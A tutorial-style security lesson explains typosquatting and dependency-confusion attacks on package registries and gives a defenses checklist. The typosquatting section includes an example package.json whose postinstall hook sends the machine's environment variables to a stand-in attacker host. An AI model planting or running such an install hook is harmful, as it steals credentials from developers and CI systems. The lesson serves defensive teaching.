# L05 — Typosquatting, Dependency Confusion, and the Hostile Package

> **Nobody installs malware on purpose**: yet that is exactly what supply-chain attackers count on — they make malware look indistinguishable from the package you meant to install.

**Tier:** Intermediate  ·  **Lesson handle:** An attacker's-eye walkthrough of a typosquat and a dependency-confusion attack against a plausibly-named internal package, plus a defenses checklist covering scope/namespace strategy, registry routing, install-script policy, and lockfile-diff alarms.

---

## Intuition

Picture a busy street market. You need coffee beans from the well-known roaster at stall 42 — "Colombian House." You are walking fast, juggling your phone, and you stop at stall 41 instead. The sign says "Columbian House." One letter off. The stall looks identical: same sacks, same aesthetic, same approximate price. You buy, go home, make coffee. You never notice.

That is **typosquatting**. The attacker set up a stall one door down with a near-identical sign, stocked it with something that looks like what you wanted, and waited for you to walk fast.

Now imagine a different attack. You work for a company that has an internal supplier called "Acme-Core" who delivers components only to your team. One day a stranger walks up to the market gate, announces that they are also called "Acme-Core," and offers the same components at a louder voice and a slightly higher version number. The gate keeper — the resolver — hears two stalls claiming the same name and picks the one shouting the higher version, which happens to be the public stranger, not your internal supplier. You typed nothing wrong. The namespace itself was ambiguous, and the resolver's tie-breaking rule chose the impostor.

That is **dependency confusion**. You did not make a typo. The attacker found a gap between your private registry and the public one and exploited the resolver's preference for higher version numbers.

In both cases the box of "coffee" you take home has a trapdoor in the bottom. The moment you open it — the moment the package installs — the trapdoor triggers. In package terms, that trapdoor is a **lifecycle script**: a fragment of arbitrary code that runs automatically at install time, before you have run a single line of your own application.

This lesson traces both attacks from the attacker's side, explains the mechanics that make each one work, and then builds the defenses that close those gaps in your own project.

---

## What's actually happening

### Typosquatting: the near-miss name

Every popular package registry is a publicly writable namespace. Anyone can publish a package with any name that has not already been taken. Attackers study the download statistics for popular packages and then register names that are one or two keystrokes away from the real thing.

The vectors are predictable:

- **Transposition**: `reqeusts` instead of `requests`, `lodaash` instead of `lodash`. Your fingers know the shape of a word better than the exact order of its letters.
- **Omission**: `reqests`, `loash`. A single key skipped in a fast run.
- **Substitution**: replacing a letter with an adjacent key — `requists`, `iodash` (lowercase L and uppercase i are visually identical in many fonts).
- **Addition**: `requests2`, `lodash-js`. Looks like a reasonable variant or fork.
- **Homoglyphs**: using a Unicode character that renders identically to an ASCII letter. `ⅼodash` uses a Roman numeral small L, not a Latin l. In a terminal font they are indistinguishable.
- **Copy-paste from untrusted sources**: a tutorial blog post, a StackOverflow answer, a README rendered in a browser — any of these can contain a subtly wrong name that you copy directly into your terminal without reading character by character.

The attacker's investment is low. Registering a package name costs nothing. Publishing a package that passes a casual glance requires only that the package contain some plausible code in `index.js` and a `package.json` with a description that mirrors the real package. The malicious payload is often embedded in an `install` script — a few dozen obfuscated lines that run before you see anything:

```json
{
  "name": "reqeusts",
  "version": "1.0.0",
  "scripts": {
    "postinstall": "node -e \"require('https').get('https://attacker.example/c?d='+Buffer.from(JSON.stringify(process.env)).toString('base64'))\""
  }
}
```

The payload hides in `postinstall`, one character-transposition away from a name millions of developers type daily, and it fires before anyone opens a single line of the package's real code.

The real `requests` Python library has billions of downloads. Even a tiny fraction of typo errors across that install base represents thousands of compromised machines. Attackers do not need a high hit-rate. They need volume on their side, and the open ecosystem provides it.

### Dependency confusion: the impostor with your colleague's exact name

Dependency confusion is more subtle because it does not require you to make any mistake at all. It exploits the trust model of multi-registry setups.

Here is how it works in practice. Suppose your organization has an internal npm registry — call it `registry.acme.internal` — that hosts a package named `acme-auth`. Your developers depend on `acme-auth` in dozens of services. The package is private. It is never published to the public npm registry. Its version is currently `1.4.2`.

An attacker discovers the name `acme-auth`. They might find it in a public GitHub repository where someone accidentally committed a `package.json` or a `package-lock.json`. They might find it in a job posting that lists your internal tooling. They might simply guess common internal naming conventions. Then they publish a package called `acme-auth` to the public npm registry at version `9.0.0` — a version number much higher than your internal one.

Now consider what happens when a developer on your team runs `npm install` on a machine whose `.npmrc` is configured to check the public registry as a fallback, or in a CI environment where the private registry configuration was not propagated correctly. The resolver sees two candidates for `acme-auth`: your internal `1.4.2` and the public `9.0.0`. Without explicit scope routing, many resolver configurations resolve ambiguity by taking the higher version. The resolver pulls `9.0.0` from the public registry. You installed the impostor. You typed nothing wrong.

```mermaid
sequenceDiagram
    participant Dev as Developer/CI
    participant PM as Package Manager
    participant Priv as Private Registry
    participant Pub as Public Registry

    Dev->>PM: install acme-auth
    PM->>Priv: check acme-auth versions
    Priv-->>PM: acme-auth@1.4.2
    PM->>Pub: check acme-auth versions (no scope routing)
    Pub-->>PM: acme-auth@9.0.0
    PM->>PM: pick highest version across registries
    PM-->>Dev: installs acme-auth@9.0.0 from Pub
```
*Dependency confusion: without explicit scope routing, the resolver compares versions across both registries and pulls the higher-numbered public impostor.*

The attack was first publicly described and demonstrated by a security researcher who tested it against several large organizations and found it effective. The technique spread rapidly because the root cause — a resolver that trusts both registries equally — exists in a large number of real-world setups. The fix is not hard, but you have to know the failure mode to close it.

The asymmetry that makes dependency confusion dangerous: with typosquatting, a developer making a fast typo is the trigger. With dependency confusion, a correctly-spelled dependency can route to the wrong registry if the routing is not configured deliberately.

### The install-time attack surface: lifecycle scripts

Both attacks share the same final delivery mechanism: the **lifecycle script**. Understanding why this is so powerful is essential to understanding why these attacks are so dangerous.

When you run `npm install`, or `pip install`, or `yarn`, the package manager does more than copy files. For npm-ecosystem packages, it executes scripts declared in `package.json` under specific hooks. The `preinstall`, `install`, and `postinstall` hooks run in order, with the shell of the system doing the running. These hooks were designed for legitimate purposes: compiling native addons, generating files, checking platform compatibility. A package like `node-sass` historically compiled C++ code at install time using these hooks.

The problem is that the same mechanism that compiles a native addon can also:

- Read environment variables (including secrets your CI system injected: `AWS_SECRET_ACCESS_KEY`, `NPM_TOKEN`, `GITHUB_TOKEN`)
- Write to the filesystem
- Open a network connection to an attacker-controlled server and upload everything it found
- Modify other files on the machine
- Persist a backdoor

And it does all of this **before your application code runs**. The attack fires at `npm install`, not at `node app.js`. By the time your developer or CI pipeline even gets to the point of running your code, the payload has already executed and the damage is done.

Lifecycle scripts are JavaScript (for npm packages) but they can shell out to anything the OS supports. Attackers wrap their payload in obfuscated code — base64-encoded strings, hex-encoded strings, arrays of character codes concatenated at runtime — specifically to defeat naive text searches and automated scanners that look for obvious strings like `process.env.AWS_SECRET_ACCESS_KEY`.

The install-time attack surface is broad because:

1. **Every dependency in your tree has this attack surface** — not just your direct dependencies. A malicious package three levels deep in your transitive tree gets the same shell access as one you declared yourself.
2. **CI runners are the prime target** — CI environments are rich in injected secrets (deploy keys, cloud credentials, tokens for publishing) and often have outbound network access. A single compromised CI install can exfiltrate all of those at once.
3. **The attack is invisible in the output** — `npm install` produces a lot of output. A lifecycle script running in the background does not announce itself. Unless you are auditing every script before running install, you will not see it.

### Mitigations: closing the gap at every layer

No single mitigation is sufficient. The defenses are layered, and each layer closes one of the vectors described above.

**Scope and namespace internal packages.** In the npm ecosystem, scoped packages are prefixed with `@orgname/`. A package named `acme-auth` is ambiguous — it could be internal or public. A package named `@acme/auth` is unambiguous: the `@acme` scope is yours, and you control what resolves under it. Dependency confusion becomes structurally much harder when your internal names live in a namespace that you have either claimed on the public registry (so no attacker can publish into it) or locked to your private registry exclusively via scope routing.

In other ecosystems the mechanism differs but the principle is the same. Python internal packages published to a private PyPI mirror should have names that are clearly internal — a common convention is a prefix like `acme-` for all internal packages combined with a registry configuration that routes them correctly. Go modules use module paths rooted at your domain, which are inherently scoped by the domain name you control.

**Registry routing / scope routing.** Claiming a namespace is necessary but not sufficient. You must also configure your package manager to route requests for that namespace to your private registry and never fall through to the public one. In npm, `.npmrc` maps scopes to registries:

```
@acme:registry=https://registry.acme.internal
```

With this configuration, any package under `@acme/` resolves against your private registry. The public npm registry is never consulted for that scope. An attacker cannot route you to a public impostor because the resolver is not checking the public registry for that scope at all.

The critical detail: this configuration must be present and correct in every environment where install runs — developer machines, CI runners, Docker build contexts, and deployment pipelines. A single environment where the `.npmrc` is absent or misconfigured is the environment where the attack succeeds.

**Claim your namespace on the public registry.** Even if you route correctly, it is worth publishing placeholder packages under your namespace on the public registry — empty or stub packages that simply declare ownership. This means that even if someone manages to circumvent your routing, the public registry already has a legitimate entry under your name that you control, and the attacker cannot publish a higher-versioned impostor into your claimed namespace.

**Disable or vet install scripts.** The most aggressive mitigation is to disable lifecycle scripts entirely. In npm, this can be done with the `--ignore-scripts` flag or the `ignore-scripts=true` setting in `.npmrc`. The tradeoff is real: some packages legitimately need install scripts (native addons being the canonical case). But for most web application dependencies, install scripts are not needed, and disabling them removes the primary delivery mechanism for install-time attacks.

If you cannot disable scripts globally, establish a policy: any package that requires an install script must be reviewed and explicitly approved before it is added to your dependency tree. This is a social and process control rather than a purely technical one, but it dramatically raises the cost of an attack.

Tools like `npm audit signatures` verify that published packages were signed by the registry's signing key, which does not prevent a malicious package from being signed but does prevent unsigned/tampered packages. Separate tooling in the ecosystem focuses specifically on detecting postinstall scripts that appear to exfiltrate data, though no automated scanner catches everything.

**Treat surprise transitive dependencies as a signal.** When you run `npm install` and commit the resulting lockfile, or when a dependency update PR lands, the lockfile diff shows you exactly what changed. A new transitive dependency appearing in a lockfile diff without any corresponding change in your declared dependencies is a signal worth investigating. It might be innocent — an upstream package added a new dependency. But it is also what a dependency confusion attack looks like in the lockfile: a package you did not ask for showing up, at an unexpectedly high version, from the public registry.

Building a habit of reading lockfile diffs with the same attention you give source-code diffs is a meaningful defense. It is not foolproof — large dependency trees produce noisy diffs — but combining it with automated alerting (diff analysis in CI that flags packages newly appearing from a registry you did not expect) brings it within operational range.

---

## The workflow (copy this)

This workflow walks through modeling both attacks against your own project, then building the defenses checklist.

**Step 1: Inventory your direct dependencies and their exact names.**
Open your manifest (`package.json`, `requirements.txt`, `go.mod`) and list every direct dependency by its full, exact name. For each one, ask: is this name plausible to mistype? Are there common transpositions (doubled letters, swapped adjacent letters, an omitted character)? You are not trying to be exhaustive — you are sensitizing yourself to which of your daily `install` commands are high-risk.

**Step 2: Search the public registry for near-miss names.**
For your three or four most-installed packages, manually search the public registry for their common typo variants. Notice whether any near-miss names exist and when they were published. This is the attacker's reconnaissance step done from your side. You are not trying to enumerate every possible typo — you are checking whether an obvious-looking squatter already exists for your highest-volume installs.

**Step 3: List your internal / private package names.**
If your organization has a private registry, list the package names it hosts. For each name: is it scoped? Is the scope claimed on the public registry? If you searched the public registry for that exact name, would you find anything?

**Step 4: Model the dependency-confusion attack.**
For each unscoped internal package name, answer: if an attacker published this exact name to the public registry at version `99.0.0`, what would your current resolver do? Check your `.npmrc` or equivalent configuration. If there is no explicit scope routing for this package, your resolver would likely pull the public impostor. Mark these as vulnerabilities.

**Step 5: Audit your install-script exposure.**
Run `npm ls --parseable` (or equivalent) to get your full resolved dependency list. For a representative sample of packages, check their `package.json` for `scripts.postinstall`, `scripts.install`, `scripts.preinstall`. Notice which packages run code at install time. Ask: do you know what each one does? Has each one been reviewed? The goal is not to achieve zero install scripts — it is to make the list conscious and deliberate.

**Step 6: Build the defenses checklist (the artifact below).**
Use the template in the next section to document your current state, your gaps, and the concrete changes needed. This checklist is the deliverable you hand to your team or use as a PR description when hardening your project.

---

## Produce the artifact

The artifact is two parts: an attacker's-eye walkthrough (to build intuition for your specific project), and the defenses checklist.

```markdown
## Attacker's-Eye Walkthrough

### Typosquat scenario
Target package: [name of a high-frequency dependency in your project]
Near-miss names: [list 3-5 plausible typos]
Public registry check: [does any near-miss name exist? when was it published?]
Attack vector: developer runs `npm install [typo'd name]` from a blog post / copy-paste
Install-script risk: [does the real package run install scripts? would a squatter's version?]
Current defense: [none / developer vigilance / lockfile locks real version]
Gap: [if there is no lockfile enforcement or scope, the typo would succeed]

### Dependency confusion scenario
Target internal package: [name of an unscoped internal package]
Private registry: [your internal registry URL]
Public registry check: [is this name taken on the public registry? what version if so?]
Resolver config: [does your .npmrc route this name to the private registry explicitly?]
Attack vector: attacker publishes [package-name]@99.0.0 to public registry
Environment at risk: [CI runner if .npmrc is not propagated; developer machines with fallback config]
Current defense: [none / scope routing / name claimed on public registry]
Gap: [specific misconfiguration or missing control]

---

## Defenses Checklist

### Namespace and scoping
- [ ] All internal packages are scoped under @orgname/ (or equivalent prefix for the ecosystem)
- [ ] The @orgname scope is claimed on the public registry (even as a stub)
- [ ] No internal packages share an exact name with any public registry entry

### Registry routing
- [ ] .npmrc (or equivalent) maps @orgname scope to the private registry explicitly
- [ ] The private registry config is present in: [ ] developer dotfiles [ ] CI runner config [ ] Docker build context [ ] deployment pipeline
- [ ] No environment has a fallback that allows private-name resolution against the public registry

### Install-script policy
- [ ] `ignore-scripts=true` is set in .npmrc OR each install-script-running package has been reviewed and approved
- [ ] CI runs install with `--ignore-scripts` unless a native-addon dependency requires otherwise
- [ ] Any new dependency that adds an install script triggers a review step before merging

### Lockfile hygiene
- [ ] Lockfile diffs are reviewed on every dependency update PR
- [ ] New transitive dependencies appearing in a lockfile diff are investigated before merging
- [ ] CI uses strict install (lockfile-only, refuses to modify lockfile) — e.g., `npm ci` rather than `npm install`
- [ ] An alert or CI check flags packages resolving from an unexpected registry

### Developer habits
- [ ] Team members type package names character-by-character or copy from the official registry URL, not from third-party blog posts
- [ ] Install commands from tutorials are verified against the official registry before running
- [ ] Package names in copy-pasted snippets are checked against known-good names before execution
```

---

## Pitfalls

**Pitfall 1: Copy-pasting install commands without reading the name**
The tell: your install habit is "read the tutorial, copy the command block, paste into terminal, run." You have never typed `npm install requests` character by character in your life.
Fix: Before running any install command from an external source, read the package name against the official registry listing. A five-second check is sufficient. If you install from a lockfile exclusively (which you should in CI), the lockfile is the gating artifact and this risk is bounded there.

**Pitfall 2: Leaving internal package names unscoped**
The tell: your internal registry hosts packages named things like `auth-service`, `core-utils`, `api-client` — flat names with no namespace prefix.
Fix: Migrate internal packages to a scoped namespace. In npm this means `@acme/auth-service`. It is a one-time rename that requires updating all consumers, but it closes the dependency-confusion namespace gap permanently. During migration, claim the unscoped names on the public registry as stubs so no attacker can squat them while the migration is in progress.

**Pitfall 3: Resolver config that allows public fallback for private names**
The tell: your `.npmrc` sets up the private registry but does not map the scope explicitly. Your setup uses `registry=https://registry.acme.internal` as the default registry, which means all unknown names fall through to public npm anyway (or the inverse: public npm is the default and private is only consulted for a scope).
Fix: Explicitly map your private scope to your private registry with a scope-specific line. Audit the resulting configuration in every environment — developer machines, CI runners, Dockerfile `RUN npm install` layers — by printing the effective `.npmrc` and verifying the routing.

**Pitfall 4: Running install scripts unconditionally in CI**
The tell: your CI pipeline runs `npm install` (not `npm ci`) and has never set `ignore-scripts`. Your CI runner has broad IAM permissions or injected cloud credentials.
Fix: Switch CI to `npm ci --ignore-scripts` as a baseline. Evaluate each package that legitimately requires an install script (native addons, platform-detection utilities) and add them to an explicit allowlist. For everything else, the install script simply does not run in CI.

**Pitfall 5: Waving through new transitive dependencies in lockfile diffs**
The tell: when a Dependabot or Renovate PR adds a new package version, reviewers approve it by checking whether the tests pass — they do not read the lockfile diff. A new transitive dependency appearing in the lockfile goes unnoticed.
Fix: Add a CI step or PR checklist item that surfaces newly-added transitive packages. It does not need to block everything automatically — it needs to create a human decision point for packages appearing from unexpected sources. Something as simple as a script that diffs the lockfile and reports any packages not in the previous lockfile on a known-trusted registry is sufficient to create that signal.

**Pitfall 6: Believing the private registry protects you from all confusion attacks**
The tell: you have a private registry and you believe that because your developers always point at it, dependency confusion cannot reach you.
Fix: The private registry protects you only if the routing is correct and complete in every environment. The attack exploits gaps — a CI runner configured differently, a Docker layer that installs without the right `.npmrc`, a developer who cloned on a new machine and has not set up the private registry config. Map every environment where `install` runs and verify each one independently.

---

## Terms used

- **Supply-chain attack**: an attack that reaches a target not directly but through a trusted dependency, build tool, or process in their software supply chain.
- **Package registry**: a centralized service where packages are published and from which package managers resolve and download them (e.g., npm, PyPI, Maven Central).
- **Typosquatting**: registering a package name that is one or a few keystrokes different from a popular legitimate package, hoping that users will install it by mistake.
- **Dependency confusion**: a supply-chain attack in which an attacker publishes a package on a public registry with the same name as a private/internal package, at a higher version, exploiting resolver preference to pull the attacker's package instead of the intended one.
- **Namespacing / scoped package**: a naming convention (e.g., `@orgname/package-name` in npm) that places a package under an organization-controlled prefix, reducing ambiguity between internal and public packages.
- **Registry routing / scope routing**: configuration that maps specific package names or scopes to specific registries, ensuring that internal names resolve against the internal registry and are never looked up on the public one.
- **Lifecycle script (postinstall)**: a script declared in a package manifest that runs automatically during the install phase, before the installing application's code runs; the primary mechanism for install-time attacks.
- **Install-time attack surface**: all the code that can execute on a developer's machine or CI runner as a direct consequence of running a package install command, including all lifecycle scripts of all packages in the resolved tree.
- **Payload**: the malicious code embedded in an attacker's package, typically executed via a lifecycle script.
- **Obfuscation**: techniques used to disguise malicious code — encoding strings as base64, hex, or character-code arrays — to evade text-based scanning.
- **Transitive dependency**: a dependency of a dependency — any package in your resolved tree that you did not declare directly but that was pulled in by a package you declared (or by a package that was itself transitive).
- **Dependency tree**: the full graph of direct and transitive dependencies that your package manager resolves for your project.
- **Lockfile**: a file generated by the package manager that records the exact resolved version and integrity hash of every package in the dependency tree; the basis for reproducible, tamper-detectable installs.
- **Lockfile diff**: the set of changes to the lockfile between two states, reviewed when updating dependencies to detect unexpected additions or registry changes.
- **Strict install (lockfile-only install)**: a package manager mode (e.g., `npm ci`) that installs exactly what the lockfile specifies and fails if the lockfile would need to change, rather than resolving and modifying it.
- **Integrity hash**: a cryptographic hash (typically SHA-512 in npm) stored in the lockfile alongside each resolved package, verified at install time to confirm the downloaded bytes match what was originally resolved.
- **Manifest**: the file (e.g., `package.json`, `requirements.txt`) that declares a project's direct dependencies and their version ranges.
- **Phone-home / exfiltration**: the action of a malicious payload collecting sensitive data (environment variables, credentials, filesystem contents) and transmitting it to an attacker-controlled server.
- **CI/CD pipeline**: the automated system that builds, tests, and deploys software; a high-value target for supply-chain attacks because it has access to secrets and broad system permissions.
- **Blast radius**: the scope of damage if an attack succeeds — what secrets, systems, and downstream effects are reachable from the compromised environment.

---

## Going deeper

**Read:**
- Alex Birsan's original dependency confusion research post (2021) — the paper that formally demonstrated the attack against major technology companies and prompted widespread response from registry operators and package managers. Search for "dependency confusion Alex Birsan" to find the original write-up. Reading it is the fastest way to understand the attack from the attacker's perspective.
- The npm documentation on scopes and `.npmrc` configuration — the official reference for how scope routing actually works and the edge cases.
- OWASP's guidance on protecting against dependency confusion in enterprise environments.

**Practice:**
- Take one real project you own or maintain. Run through the entire workflow section of this lesson: inventory names, check the public registry for confusion opportunities, audit your `.npmrc` in every environment, enumerate install scripts.
- Set up a test `.npmrc` that explicitly routes a fake scope to a fake private registry, then verify (without actually installing a malicious package) that a package under that scope does not resolve against the public registry.
- Read the `postinstall` script of five packages in your current `node_modules`. Most will be benign. The exercise is to make the habit conscious.

**Bridge to Rung 6:**
This lesson ends at the moment the hostile package installs successfully. You now understand how it arrived and what structural gaps made that arrival possible. But the story does not end at install. Once on your machine or in your CI runner, the package executes its payload. Rung 6 — *Anatomy of a Compromise: The Phone-Home and the Blast Radius* — opens the box and traces what a real payload does next: how it finds secrets, how it exfiltrates them, why CI is the prime target, and how you bound the damage by limiting what secrets a build actually needs and what network destinations it can reach. The defenses in Rung 6 (egress control, secret minimization, build isolation) are the complement to the arrival-prevention defenses you built here.
